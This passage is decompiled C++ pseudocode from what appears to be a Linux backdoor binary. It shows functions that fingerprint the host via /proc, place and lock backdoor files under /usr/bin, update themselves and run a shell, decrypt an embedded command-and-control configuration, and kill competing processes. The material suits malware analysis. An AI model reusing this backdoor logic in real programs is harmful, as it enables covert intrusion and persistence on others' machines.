  char *pcVar1;
  undefined4 uVar2;
  in_addr_t iVar3;
  int iVar4;
  undefined4 *puVar5;
  undefined1 local_64 [4];
  undefined1 local_60 [4];
  char local_5c [20];
  char local_48 [20];
  in_addr_t local_34;
  vector<char,std::allocator<char>> local_30 [12];
  vector<char,std::allocator<char>> local_24 [12];
  FILE *local_18;
  int local_14;
  
  std::vector<char,std::allocator<char>>::vector(local_24,0x200);
                    /* try { // try from 08074355 to 08074359 has its CatchHandler @ 08074535 */
  std::vector<char,std::allocator<char>>::vector(local_30,0x200);
  local_34 = *(in_addr_t *)(this + 0x54);
                    /* try { // try from 0807437f to 08074504 has its CatchHandler @ 0807450a */
  if ((local_34 != 0) && (local_18 = fopen("/proc/net/arp","r"), local_18 != (FILE *)0x0)) {
    local_14 = 0;
    do {
      do {
        iVar4 = feof(local_18);
        if (iVar4 != 0) goto LAB_080744fa;
        puVar5 = &GetGateMac()::C_55;
        pcVar1 = local_48;
        for (iVar4 = 5; iVar4 != 0; iVar4 = iVar4 + -1) {
          *(undefined4 *)pcVar1 = *puVar5;
          puVar5 = puVar5 + 1;
          pcVar1 = pcVar1 + 4;
        }
        puVar5 = &GetGateMac()::C_56;
        pcVar1 = local_5c;
        for (iVar4 = 5; iVar4 != 0; iVar4 = iVar4 + -1) {
          *(undefined4 *)pcVar1 = *puVar5;
          puVar5 = puVar5 + 1;
          pcVar1 = pcVar1 + 4;
        }
        __n = std::vector<char,std::allocator<char>>::size();
        __s = (void *)std::vector<char,std::allocator<char>>::operator[](local_24,0);
        memset(__s,0,__n);
        iVar4 = std::vector<char,std::allocator<char>>::size();
        pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_24,0);
        fgets(pcVar1,iVar4 + -1,local_18);
        local_14 = local_14 + 1;
      } while (local_14 == 1);
      uVar2 = std::vector<char,std::allocator<char>>::operator[](local_30,0);
      pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_24,0);
      sscanf(pcVar1,"%16s 0x%d 0x%d %20s %s",local_48,local_60,local_64,local_5c,uVar2);
      iVar3 = inet_addr(local_48);
    } while (iVar3 != local_34);
    sscanf(local_5c,"%2x:%2x:%2x:%2x:%2x:%2x",this + 0x58,this + 0x59,this + 0x5a,this + 0x5b,
           this + 0x5c,this + 0x5d);
LAB_080744fa:
    fclose(local_18);
  }
                    /* try { // try from 0807452b to 0807452f has its CatchHandler @ 08074535 */
  std::vector<char,std::allocator<char>>::~vector(local_30);
  std::vector<char,std::allocator<char>>::~vector(local_24);
  return;
}

// ---- GetGateIp @ 08074570 ----

/* CStatBase::GetGateIp() */

void __thiscall CStatBase::GetGateIp(CStatBase *this)

{
  size_t __n;
  void *__s;
  char *pcVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  int iVar4;
  int local_40;
  undefined1 local_3c [4];
  vector<char,std::allocator<char>> local_38 [12];
  vector<char,std::allocator<char>> local_2c [12];
  vector<char,std::allocator<char>> local_20 [12];
  FILE *local_14;
  int local_10;
  
  std::vector<char,std::allocator<char>>::vector(local_20,0x200);
                    /* try { // try from 08074595 to 08074599 has its CatchHandler @ 08074753 */
  std::vector<char,std::allocator<char>>::vector(local_2c,8);
                    /* try { // try from 080745a9 to 080745ad has its CatchHandler @ 08074728 */
  std::vector<char,std::allocator<char>>::vector(local_38,0x200);
                    /* try { // try from 080745be to 080746e6 has its CatchHandler @ 080746f3 */
  local_14 = fopen("/proc/net/route","r");
  if (local_14 != (FILE *)0x0) {
    local_10 = 0;
    do {
      do {
        iVar4 = feof(local_14);
        if (iVar4 != 0) goto LAB_080746dc;
        __n = std::vector<char,std::allocator<char>>::size();
        __s = (void *)std::vector<char,std::allocator<char>>::operator[](local_20,0);
        memset(__s,0,__n);
        iVar4 = std::vector<char,std::allocator<char>>::size();
        pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_20,0);
        fgets(pcVar1,iVar4 + -1,local_14);
        local_10 = local_10 + 1;
      } while (local_10 == 1);
      uVar2 = std::vector<char,std::allocator<char>>::operator[](local_38,0);
      uVar3 = std::vector<char,std::allocator<char>>::operator[](local_2c,0);
      pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_20,0);
      sscanf(pcVar1,"%5s %8x %8x %s",uVar3,local_3c,&local_40,uVar2);
    } while (local_40 == 0);
    *(int *)(this + 0x54) = local_40;
LAB_080746dc:
    fclose(local_14);
  }
                    /* try { // try from 08074714 to 08074718 has its CatchHandler @ 08074728 */
  std::vector<char,std::allocator<char>>::~vector(local_38);
                    /* try { // try from 08074749 to 0807474d has its CatchHandler @ 08074753 */
  std::vector<char,std::allocator<char>>::~vector(local_2c);
  std::vector<char,std::allocator<char>>::~vector(local_20);
  return;
}

// ---- GetCpuSpd @ 08074824 ----

/* CStatBase::GetCpuSpd() */

void __thiscall CStatBase::GetCpuSpd(CStatBase *this)

{
  size_t __n;
  void *__s;
  char *pcVar1;
  byte *pbVar2;
  int iVar3;
  byte *pbVar4;
  bool bVar5;
  bool bVar6;
  vector<char,std::allocator<char>> local_28 [12];
  undefined4 local_1c;
  undefined4 local_18;
  FILE *local_14;
  
  local_18 = 0;
  local_1c = 0;
  std::vector<char,std::allocator<char>>::vector(local_28,0x80);
                    /* try { // try from 0807485c to 08074987 has its CatchHandler @ 0807498d */
  local_14 = fopen("/proc/cpuinfo","r");
  if (local_14 != (FILE *)0x0) {
    do {
      iVar3 = feof(local_14);
      if (iVar3 != 0) {
        fclose(local_14);
        goto LAB_080749b0;
      }
      __n = std::vector<char,std::allocator<char>>::size();
      __s = (void *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
      memset(__s,0,__n);
      iVar3 = std::vector<char,std::allocator<char>>::size();
      pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
      fgets(pcVar1,iVar3 + -1,local_14);
      pbVar2 = (byte *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
      bVar5 = (undefined1 *)0xffffffef < &stack0xffffffa4;
      bVar6 = &stack0x00000000 == (undefined1 *)0x4c;
      iVar3 = 7;
      pbVar4 = &DAT_08102aaa;
      do {
        if (iVar3 == 0) break;
        iVar3 = iVar3 + -1;
        bVar5 = *pbVar2 < *pbVar4;
        bVar6 = *pbVar2 == *pbVar4;
        pbVar2 = pbVar2 + 1;
        pbVar4 = pbVar4 + 1;
      } while (bVar6);
    } while ((!bVar5 && !bVar6) != bVar5);
    pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
    sscanf(pcVar1,"cpu MHz         : %d.%d");
    *(undefined4 *)(this + 4) = local_18;
    fclose(local_14);
  }
LAB_080749b0:
  std::vector<char,std::allocator<char>>::~vector(local_28);
  return;
}

// ---- GetLocalDevicesInfo @ 080749c8 ----

/* CStatBase::GetLocalDevicesInfo() */

undefined4 __thiscall CStatBase::GetLocalDevicesInfo(CStatBase *this)

{
  size_t __n;
  void *__s;
  char *pcVar1;
  undefined4 uVar2;
  int iVar3;
  byte *pbVar4;
  byte *pbVar5;
  bool bVar6;
  bool bVar7;
  undefined4 local_58;
  CDevice local_4c [4];
  char local_48;
  char local_47;
  char local_46;
  char local_45;
  char local_44;
  char local_43;
  byte local_3c [8];
  vector<char,std::allocator<char>> local_34 [12];
  vector<char,std::allocator<char>> local_28 [12];
  FILE *local_1c;
  int local_18;
  uint local_14;
  
  std::vector<char,std::allocator<char>>::vector(local_28,0x200);
                    /* try { // try from 080749f1 to 080749f5 has its CatchHandler @ 08074c5a */
  std::vector<char,std::allocator<char>>::vector(local_34,0x200);
                    /* try { // try from 08074a06 to 08074b6d has its CatchHandler @ 08074c2f */
  local_1c = fopen("/proc/net/dev","r");
  if (local_1c == (FILE *)0x0) {
    local_58 = 0xffffffff;
  }
  else {
    local_18 = 0;
    while (iVar3 = feof(local_1c), iVar3 == 0) {
      local_3c[0] = 0;
      local_3c[1] = 0;
      local_3c[2] = 0;
      local_3c[3] = 0;
      local_3c[4] = 0;
      local_3c[5] = 0;
      local_3c[6] = 0;
      local_3c[7] = 0;
      __n = std::vector<char,std::allocator<char>>::size();
      __s = (void *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
      memset(__s,0,__n);
      iVar3 = std::vector<char,std::allocator<char>>::size();
      pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
      fgets(pcVar1,iVar3 + -1,local_1c);
      if ((local_18 == 1) || (local_18 = local_18 + 1, local_18 == 1)) {
        bVar6 = true;
      }
      else {
        bVar6 = false;
      }
      if (!bVar6) {
        uVar2 = std::vector<char,std::allocator<char>>::operator[](local_34,0);
        pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
        sscanf(pcVar1,"%5s %s",local_3c,uVar2);
        local_14 = 0;
        while( true ) {
          bVar6 = local_14 < 7;
          bVar7 = local_14 == 7;
          if (7 < local_14) break;
          bVar6 = local_3c[local_14] < 0x3a;
          bVar7 = local_3c[local_14] == 0x3a;
          if (bVar7) {
            local_3c[local_14] = 0;
            break;
          }
          local_14 = local_14 + 1;
        }
        iVar3 = 3;
        pbVar4 = local_3c;
        pbVar5 = &DAT_08102ae7;
        do {
          if (iVar3 == 0) break;
          iVar3 = iVar3 + -1;
          bVar6 = *pbVar4 < *pbVar5;
          bVar7 = *pbVar4 == *pbVar5;
          pbVar4 = pbVar4 + 1;
          pbVar5 = pbVar5 + 1;
        } while (bVar7);
        if ((!bVar6 && !bVar7) != bVar6) {
          CDevice::CDevice(local_4c);
                    /* try { // try from 08074b7f to 08074bce has its CatchHandler @ 08074bd4 */
          iVar3 = GetLocalDeviceInfo(this,(char *)local_3c,local_4c);
          if ((-1 < iVar3) &&
             ((((local_48 != '\0' || (local_47 != '\0')) || (local_46 != '\0')) ||
              (((local_45 != '\0' || (local_44 != '\0')) || (local_43 != '\0')))))) {
            std::vector<CDevice,std::allocator<CDevice>>::push_back
                      ((vector<CDevice,std::allocator<CDevice>> *)(this + 0x44),local_4c);
          }
                    /* try { // try from 08074bf5 to 08074c22 has its CatchHandler @ 08074c2f */
          CDevice::~CDevice(local_4c);
        }
      }
    }
    fclose(local_1c);
    local_58 = 0;
  }
                    /* try { // try from 08074c50 to 08074c54 has its CatchHandler @ 08074c5a */
  std::vector<char,std::allocator<char>>::~vector(local_34);
  std::vector<char,std::allocator<char>>::~vector(local_28);
  return local_58;
}

// ---- SetBeikongPathfile @ 0807684c ----

/* CSysTool::SetBeikongPathfile() */

void CSysTool::SetBeikongPathfile(void)

{
  size_t __n;
  void *__buf;
  string local_10 [4];
  int local_c;
  
  local_c = open("/tmp/notify.file",0x242);
  if (-1 < local_c) {
    std::string::string(local_10);
                    /* try { // try from 0807688b to 080768d0 has its CatchHandler @ 080768d6 */
    CUtility::GetModuleFullPath(local_10);
    __n = std::string::length(local_10);
    __buf = (void *)std::string::c_str(local_10);
    write(local_c,__buf,__n);
    close(local_c);
    std::string::~string(local_10);
  }
  return;
}

// ---- GetBeikongPathfile @ 0807690e ----

/* CSysTool::GetBeikongPathfile() */

CSysTool * __thiscall CSysTool::GetBeikongPathfile(CSysTool *this)

{
  char local_10d [256];
  allocator<char> local_d;
  FILE *local_c;
  
  memcpy(local_10d,GetBeikongPathfile()::C_1237,0x100);
  local_c = fopen("/tmp/notify.file","r+");
  if (local_c != (FILE *)0x0) {
    fgets(local_10d,0xff,local_c);
    fclose(local_c);
  }
  remove("/tmp/notify.file");
  std::allocator<char>::allocator();
                    /* try { // try from 080769ad to 080769b1 has its CatchHandler @ 080769b7 */
  std::string::string((string *)this,local_10d,&local_d);
  std::allocator<char>::~allocator(&local_d);
  return this;
}

// ---- IsUnderBDDir @ 08076a00 ----

/* CSysTool::IsUnderBDDir() */

bool CSysTool::IsUnderBDDir(void)

{
  char *pcVar1;
  int iVar2;
  string local_20 [4];
  string local_1c [4];
  string local_18 [4];
  CSysTool local_14 [4];
  string local_10 [7];
  allocator<char> local_9;
  
  GetBackDoorPath(local_14);
  std::allocator<char>::allocator();
                    /* try { // try from 08076a35 to 08076a39 has its CatchHandler @ 08076a81 */
  std::string::string(local_10,"/usr/bin/",&local_9);
                    /* try { // try from 08076a4c to 08076a50 has its CatchHandler @ 08076a56 */
  std::operator+(local_18,local_10);
                    /* try { // try from 08076a77 to 08076a7b has its CatchHandler @ 08076a81 */
  std::string::~string(local_10);
  std::allocator<char>::~allocator(&local_9);
  std::string::~string((string *)local_14);
                    /* try { // try from 08076ac0 to 08076ac4 has its CatchHandler @ 08076b9d */
  std::string::string(local_1c);
                    /* try { // try from 08076af1 to 08076af5 has its CatchHandler @ 08076b72 */
  std::string::string(local_20);
                    /* try { // try from 08076b00 to 08076b38 has its CatchHandler @ 08076b58 */
  CUtility::GetModuleFullPath(local_1c);
  pcVar1 = (char *)std::string::c_str(local_1c);
  CUtility::GetPathA(local_20,pcVar1,'/');
  iVar2 = std::string::compare(local_20,local_18);
                    /* try { // try from 08076b4e to 08076b52 has its CatchHandler @ 08076b72 */
  std::string::~string(local_20);
                    /* try { // try from 08076b93 to 08076b97 has its CatchHandler @ 08076b9d */
  std::string::~string(local_1c);
  std::string::~string(local_18);
  return iVar2 == 0;
}

// ---- GetBackDoorFile @ 08076bd8 ----

/* CSysTool::GetBackDoorFile(char const*) */

CSysTool * __thiscall CSysTool::GetBackDoorFile(CSysTool *this,char *param_1)

{
  CSysTool local_14 [11];
  allocator<char> local_9;
  
  std::allocator<char>::allocator();
                    /* try { // try from 08076bfe to 08076c02 has its CatchHandler @ 08076c08 */
  std::string::string((string *)this,"/usr/bin/",&local_9);
  std::allocator<char>::~allocator(&local_9);
                    /* try { // try from 08076c41 to 08076c45 has its CatchHandler @ 08076cae */
  GetBackDoorPath(local_14);
                    /* try { // try from 08076c54 to 08076c7d has its CatchHandler @ 08076c83 */
  std::string::append((string *)this,(string *)local_14);
  std::string::append((string *)this,1,'/');
  std::string::append((string *)this,param_1);
                    /* try { // try from 08076ca4 to 08076ca8 has its CatchHandler @ 08076cae */
  std::string::~string((string *)local_14);
  return this;
}

// ---- GetBackDoorLockFile @ 08076e86 ----

/* CSysTool::GetBackDoorLockFile(char const*) */

CSysTool * __thiscall CSysTool::GetBackDoorLockFile(CSysTool *this,char *param_1)

{
  GetBackDoorFile(this,param_1);
                    /* try { // try from 08076eab to 08076eaf has its CatchHandler @ 08076eb5 */
  std::string::append((string *)this,".lock");
  return this;
}

// ---- GetSystoolFile @ 08076f86 ----

/* CSysTool::GetSystoolFile(char const*) */

CSysTool * __thiscall CSysTool::GetSystoolFile(CSysTool *this,char *param_1)

{
  CSysTool local_14 [11];
  allocator<char> local_9;
  
  std::allocator<char>::allocator();
                    /* try { // try from 08076fac to 08076fb0 has its CatchHandler @ 08076fb6 */
  std::string::string((string *)this,"/usr/bin/",&local_9);
  std::allocator<char>::~allocator(&local_9);
                    /* try { // try from 08076fef to 08076ff3 has its CatchHandler @ 08077062 */
  GetSystoolPath(local_14);
                    /* try { // try from 08077002 to 08077031 has its CatchHandler @ 08077037 */
  std::string::append((string *)this,(string *)local_14);
  std::string::append((string *)this,1,'/');
  if (param_1 != (char *)0x0) {
    std::string::append((string *)this,param_1);
  }
                    /* try { // try from 08077058 to 0807705c has its CatchHandler @ 08077062 */
  std::string::~string((string *)local_14);
  return this;
}

// ---- DoUpdate @ 080772ec ----

/* CSysTool::DoUpdate(int, char**) */

void CSysTool::DoUpdate(int param_1,char **param_2)

{
  uint uVar1;
  undefined4 uVar2;
  char cVar3;
  int iVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  undefined4 uVar7;
  char *pcVar8;
  char *pcVar9;
  uint uVar10;
  char local_234 [512];
  vector<std::string,std::allocator<std::string>> local_34 [12];
  string local_28 [4];
  string local_24 [4];
  string local_20 [4];
  string local_1c [7];
  allocator<std::string> local_15;
  CUtility local_14 [4];
  CDjfl87 local_10 [4];
  
  iVar4 = daemon(1,0);
  if (-1 < iVar4) {
    CUtility::Sleep(3000);
    CUtility::GetCurrentPathFile((char *)local_1c);
                    /* try { // try from 08077340 to 08077344 has its CatchHandler @ 080778c0 */
    std::string::string(local_20);
                    /* try { // try from 0807734f to 08077362 has its CatchHandler @ 0807788c */
    CUtility::GetModuleFullPath(local_20);
    std::string::string(local_24);
                    /* try { // try from 0807736d to 08077371 has its CatchHandler @ 08077858 */
    std::string::string(local_28);
    std::allocator<std::string>::allocator();
    std::vector<std::string,std::allocator<std::string>>::vector(local_34,&local_15);
    std::allocator<std::string>::~allocator(&local_15);
    if (param_1 == 5) {
                    /* try { // try from 080773c0 to 080773c4 has its CatchHandler @ 080777f0 */
      CUtility::GetDoFun(local_14,param_2[3]);
                    /* try { // try from 080773d3 to 080773d7 has its CatchHandler @ 080773dd */
      std::string::operator=(local_28,(string *)local_14);
                    /* try { // try from 0807740a to 080774e7 has its CatchHandler @ 080777f0 */
      std::string::~string((string *)local_14);
      memcpy(local_234,DoUpdate(int,char**)::C_1202,0x200);
      uVar5 = std::string::c_str(local_28);
      uVar2 = g_iFileSize;
      uVar10 = g_iHardStart;
      uVar1 = g_iSoftStart;
      iVar4 = atoi(param_2[4]);
      uVar6 = CUtility::IntDe(iVar4);
      uVar7 = std::string::c_str((string *)&g_strMonitorFile);
      sprintf(local_234,"%s:%d:%d:%d:%d:%s",uVar7,uVar6,uVar2,uVar10,uVar1,uVar5);
      CDjfl87::QQifu5(local_10,local_234,"Google");
                    /* try { // try from 080774f6 to 080774fa has its CatchHandler @ 08077500 */
      std::string::operator=(local_24,(string *)local_10);
                    /* try { // try from 0807752d to 080777ea has its CatchHandler @ 080777f0 */
      std::string::~string((string *)local_10);
    }
    iVar4 = atoi(param_2[1]);
    uVar1 = g_iHardStart;
    if (iVar4 == 5) {
      uVar10 = 0xffffffff;
      pcVar9 = param_2[3];
      do {
        if (uVar10 == 0) break;
        uVar10 = uVar10 - 1;
        cVar3 = *pcVar9;
        pcVar9 = pcVar9 + 1;
      } while (cVar3 != '\0');
      pcVar9 = param_2[3];
      pcVar8 = (char *)std::string::c_str(local_1c);
      CFileOp::ModifyFile(pcVar8,uVar1,0x400,pcVar9,~uVar10 - 1);
      iVar4 = std::string::length(local_24);
      pcVar9 = (char *)std::string::c_str(local_24);
      uVar1 = g_iSoftStart;
      pcVar8 = (char *)std::string::c_str(local_1c);
      CFileOp::ModifyFile(pcVar8,uVar1,0x200,pcVar9,iVar4);
      cVar3 = IsUnderBDDir();
      if (cVar3 != '\0') {
        pcVar9 = (char *)std::string::c_str(local_1c);
        HandleSystools(pcVar9);
      }
    }
    else {
      iVar4 = atoi(param_2[1]);
      if (iVar4 == 6) {
        pcVar9 = (char *)std::string::c_str(local_1c);
        CFileOp::RemoveFile(pcVar9);
        pcVar9 = (char *)std::string::c_str(local_1c);
        pcVar8 = (char *)std::string::c_str(local_20);
        CFileOp::C0pyFile(pcVar8,pcVar9);
        uVar1 = g_iHardStart;
        if (param_1 == 5) {
          uVar10 = 0xffffffff;
          pcVar9 = param_2[3];
          do {
            if (uVar10 == 0) break;
            uVar10 = uVar10 - 1;
            cVar3 = *pcVar9;
            pcVar9 = pcVar9 + 1;
          } while (cVar3 != '\0');
          pcVar9 = param_2[3];
          pcVar8 = (char *)std::string::c_str(local_1c);
          CFileOp::ModifyFile(pcVar8,uVar1,0x400,pcVar9,~uVar10 - 1);
          iVar4 = std::string::length(local_24);
          pcVar9 = (char *)std::string::c_str(local_24);
          uVar1 = g_iSoftStart;
          pcVar8 = (char *)std::string::c_str(local_1c);
          CFileOp::ModifyFile(pcVar8,uVar1,0x200,pcVar9,iVar4);
          cVar3 = IsUnderBDDir();
          if (cVar3 != '\0') {
            pcVar9 = (char *)std::string::c_str(local_1c);
            HandleSystools(pcVar9);
          }
        }
      }
    }
    pcVar9 = (char *)std::string::c_str(local_1c);
    RunLinuxShell(pcVar9);
                    /* try { // try from 0807781a to 0807781e has its CatchHandler @ 08077824 */
    std::vector<std::string,std::allocator<std::string>>::~vector(local_34);
                    /* try { // try from 0807784e to 08077852 has its CatchHandler @ 08077858 */
    std::string::~string(local_28);
                    /* try { // try from 08077882 to 08077886 has its CatchHandler @ 0807788c */
    std::string::~string(local_24);
                    /* try { // try from 080778b6 to 080778ba has its CatchHandler @ 080778c0 */
    std::string::~string(local_20);
    std::string::~string(local_1c);
  }
  return;
}

// ---- Ikdfu94 @ 08077906 ----
/* CSysTool::Ikdfu94() */

void CSysTool::Ikdfu94(void)

{
  char cVar1;
  char *pcVar2;
  int iVar3;
  string *psVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  undefined4 auStack_50 [5];
  char local_39;
  vector<std::string,std::allocator<std::string>> local_34 [12];
  string local_28 [4];
  string local_24 [4];
  string local_20 [4];
  string local_1c [4];
  CUtility local_18 [12];
  CUtility local_c [4];
  
  if (g_iGatesType == 3) {
    return;
  }
  auStack_50[0] = 0x8077920;
  cVar1 = IsUpdateTemporary();
  if (cVar1 == '\0') {
    CUtility::EString(local_c,
                      "88FD2FE8EF8D51263B037677FD30F25CBFEB57F759F711FB41956288A85E9655F54FCCD1ABAAE55CF8BFB033B8F30342EC9930E4DA755715E37BFDF38ACFCC52569DA683A2B3B87A5C571840486689B97D8E7660C3F644B1F7F00778DBDEDE4CFD0CBBB222FC42C8F8ECE125D09D98EC50E5CF8093CF81D9E4F67FBA1E6A90O963846C17933E3C078E1EC409C799C84741C04892CC25E69FED40664BC85B955BEE188A63C9A3909D187ADE7DB69A66F83878E56E2FDD7CD5866DC4AC41EFC7EE9785806DAC64C1953F6A22F99317337B9F0DF3E26C365A8075076FA258CE2F0D6AC63BD6783E2A27CEB2A2410BC80232BABE5FB2C015263E64E1BAE2369822F"
                     );
                    /* try { // try from 08077948 to 0807794c has its CatchHandler @ 08077952 */
    std::string::operator=((string *)&g_Iud76,(string *)local_c);
    std::string::~string((string *)local_c);
    pcVar2 = (char *)std::string::c_str((string *)&g_Iud76);
    CUtility::Split(local_18,pcVar2,'O');
    iVar3 = std::vector<std::string,std::allocator<std::string>>::size();
    if (iVar3 != 2) {
      _SUB_00000000 = 0;
    }
    psVar4 = (string *)
             std::vector<std::string,std::allocator<std::string>>::operator[]
                       ((vector<std::string,std::allocator<std::string>> *)local_18,0);
                    /* try { // try from 080779e3 to 080779e7 has its CatchHandler @ 08077cb8 */
    std::string::string(local_1c,psVar4);
                    /* try { // try from 080779f2 to 080779f6 has its CatchHandler @ 08077c8d */
    UYT54();
                    /* try { // try from 08077a01 to 08077a05 has its CatchHandler @ 08077c62 */
    Uidi();
                    /* try { // try from 08077a13 to 08077a7f has its CatchHandler @ 08077c37 */
    if ((g_iGatesType == 2) ||
       ((cVar1 = IsUpdateTemporary(), cVar1 == '\x01' && (cVar1 = IsUnderBDDir(), cVar1 != '\0'))))
    {
      local_39 = '\x01';
    }
    else {
      local_39 = '\0';
    }
    if (local_39 != '\0') {
      psVar4 = (string *)
               std::vector<std::string,std::allocator<std::string>>::operator[]
                         ((vector<std::string,std::allocator<std::string>> *)local_18,1);
      std::string::operator=(local_1c,psVar4);
    }
    puVar6 = auStack_50;
    cVar1 = std::string::empty(local_1c);
    if (cVar1 != '\x01') {
      std::string::string(local_28);
                    /* try { // try from 08077a93 to 08077ab8 has its CatchHandler @ 08077c0c */
      Mid89(local_28,local_1c,local_20,local_24);
      uVar5 = std::string::c_str(local_28);
      func_0x08130800(local_34,uVar5,0x3a);
      iVar3 = std::vector<std::string,std::allocator<std::string>>::size();
      if (iVar3 != 6) {
        _SUB_00000000 = 0;
      }
      psVar4 = (string *)
               std::vector<std::string,std::allocator<std::string>>::operator[](local_34,0);
                    /* try { // try from 08077afa to 08077bc7 has its CatchHandler @ 08077bf2 */
      std::string::operator=((string *)&g_strConnTgts,psVar4);
      psVar4 = (string *)
               std::vector<std::string,std::allocator<std::string>>::operator[](local_34,1);
      pcVar2 = (char *)std::string::c_str(psVar4);
      g_iGatsPort = atoi(pcVar2);
      psVar4 = (string *)
               std::vector<std::string,std::allocator<std::string>>::operator[](local_34,2);
      pcVar2 = (char *)std::string::c_str(psVar4);
      g_iGatsIsFx = atoi(pcVar2);
      psVar4 = (string *)
               std::vector<std::string,std::allocator<std::string>>::operator[](local_34,3);
      pcVar2 = (char *)std::string::c_str(psVar4);
      g_iIsService = atoi(pcVar2);
      psVar4 = (string *)
               std::vector<std::string,std::allocator<std::string>>::operator[](local_34,4);
      std::string::operator=((string *)&g_strForceNote,psVar4);
      psVar4 = (string *)
               std::vector<std::string,std::allocator<std::string>>::operator[](local_34,5);
      pcVar2 = (char *)std::string::c_str(psVar4);
      iVar3 = atoi(pcVar2);
      g_iDoBackdoor = iVar3 != 0;
                    /* try { // try from 08077be8 to 08077bec has its CatchHandler @ 08077c0c */
      std::vector<std::string,std::allocator<std::string>>::~vector(local_34);
                    /* try { // try from 08077c2d to 08077c31 has its CatchHandler @ 08077c37 */
      std::string::~string(local_28);
      puVar6 = (undefined4 *)&stack0xffffffac;
    }
    *(string **)((int)puVar6 + -0x10) = local_24;
                    /* try { // try from 08077c58 to 08077c5c has its CatchHandler @ 08077c62 */
    *(undefined4 *)((int)puVar6 + -0x14) = 0x8077c5d;
    std::string::~string(*(string **)((int)puVar6 + -0x10));
    *(string **)((int)puVar6 + -0x10) = local_20;
                    /* try { // try from 08077c83 to 08077c87 has its CatchHandler @ 08077c8d */
    *(undefined4 *)((int)puVar6 + -0x14) = 0x8077c88;
    std::string::~string(*(string **)((int)puVar6 + -0x10));
    *(string **)((int)puVar6 + -0x10) = local_1c;
                    /* try { // try from 08077cae to 08077cb2 has its CatchHandler @ 08077cb8 */
    *(undefined4 *)((int)puVar6 + -0x14) = 0x8077cb3;
    std::string::~string(*(string **)((int)puVar6 + -0x10));
    *(CUtility **)((int)puVar6 + -0x10) = local_18;
    *(undefined4 *)((int)puVar6 + -0x14) = 0x8077ce7;
    std::vector<std::string,std::allocator<std::string>>::~vector
              (*(vector<std::string,std::allocator<std::string>> **)((int)puVar6 + -0x10));
    return;
  }
  return;
}

// ---- KillPid @ 0807809a ----

/* CSysTool::KillPid(char const*) */

undefined4 CSysTool::KillPid(char *param_1)

{
  bool bVar1;
  int __pid;
  __pid_t _Var2;
  
  CUtility::Sleep(1000);
  __pid = ReadPid(param_1);
  if (0 < __pid) {
    _Var2 = getpid();
    if (_Var2 != __pid) {
      bVar1 = true;
      goto LAB_080780db;
    }
  }
  bVar1 = false;
LAB_080780db:
  if (bVar1) {
    kill(__pid,9);
    CUtility::Sleep(1000);
  }
  return 1;
}

// ---- KillGatesIfExist @ 0807810a ----

/* CSysTool::KillGatesIfExist() */

undefined1 CSysTool::KillGatesIfExist(void)

{
  char cVar1;
  undefined1 uVar2;
  char *pcVar3;
  
  pcVar3 = (char *)std::string::c_str((string *)&g_strGL);
  cVar1 = IsPidExist(pcVar3);
  if (cVar1 != '\0') {
    pcVar3 = (char *)std::string::c_str((string *)&g_strGL);
    cVar1 = KillPid(pcVar3);
    if (cVar1 != '\x01') {
      return 0;
    }
  }
  pcVar3 = (char *)std::string::c_str((string *)&g_strGL);
  uVar2 = MarkPid(pcVar3,&g_iBeikongLock);
  return uVar2;
}

// ---- KillChaos @ 0807818e ----

/* CSysTool::KillChaos() */

void CSysTool::KillChaos(void)

{
  bool bVar1;
  uint uVar2;
  char *pcVar3;
  int iVar4;
  string *this;
  uint uVar5;
  string local_5c [4];
  string local_58 [4];
  string local_54 [4];
  string local_50 [4];
  string local_4c [4];
  string local_48 [4];
  vector<std::string,std::allocator<std::string>> local_44 [15];
  allocator<std::string> local_35;
  string local_34 [4];
  string local_30 [4];
  string local_2c [4];
  string local_28 [7];
  allocator<char> local_21;
  string local_20 [4];
  string local_1c [4];
  string local_18 [4];
  DIR *local_14;
  dirent *local_10;
  uint local_c;
  
  std::allocator<std::string>::allocator();
  std::vector<std::string,std::allocator<std::string>>::vector(local_44,&local_35);
  std::allocator<std::string>::~allocator(&local_35);
                    /* try { // try from 080781d0 to 080781d4 has its CatchHandler @ 08078776 */
  Kusdf9();
                    /* try { // try from 080781df to 080781e3 has its CatchHandler @ 0807874b */
  tRd76();
                    /* try { // try from 080781f7 to 080781fb has its CatchHandler @ 08078243 */
  std::operator+(local_30,(char *)local_48);
                    /* try { // try from 0807820e to 08078212 has its CatchHandler @ 08078218 */
  std::operator+(local_4c,local_30);
                    /* try { // try from 08078239 to 0807823d has its CatchHandler @ 08078243 */
  std::string::~string(local_30);
                    /* try { // try from 08078267 to 0807826b has its CatchHandler @ 0807874b */
  std::string::~string(local_34);
                    /* try { // try from 08078276 to 0807827a has its CatchHandler @ 08078716 */
  Isuf6();
                    /* try { // try from 08078285 to 08078289 has its CatchHandler @ 080786d3 */
  tRd76();
                    /* try { // try from 0807829d to 080782a1 has its CatchHandler @ 080782e9 */
  std::operator+(local_28,(char *)local_50);
                    /* try { // try from 080782b4 to 080782b8 has its CatchHandler @ 080782be */
  std::operator+(local_54,local_28);
                    /* try { // try from 080782df to 080782e3 has its CatchHandler @ 080782e9 */
  std::string::~string(local_28);
                    /* try { // try from 0807830d to 08078311 has its CatchHandler @ 080786d3 */
  std::string::~string(local_2c);
  std::allocator<char>::allocator();
                    /* try { // try from 08078334 to 08078338 has its CatchHandler @ 0807833e */
  std::string::string(local_58,"/",&local_21);
  std::allocator<char>::~allocator(&local_21);
                    /* try { // try from 08078371 to 08078375 has its CatchHandler @ 0807864d */
  nkfsd8();
                    /* try { // try from 08078388 to 0807838c has its CatchHandler @ 080783d0 */
  std::operator+(local_20,local_58);
                    /* try { // try from 0807839b to 0807839f has its CatchHandler @ 080783a5 */
  std::string::operator=(local_58,local_20);
                    /* try { // try from 080783c6 to 080783ca has its CatchHandler @ 080783d0 */
  std::string::~string(local_20);
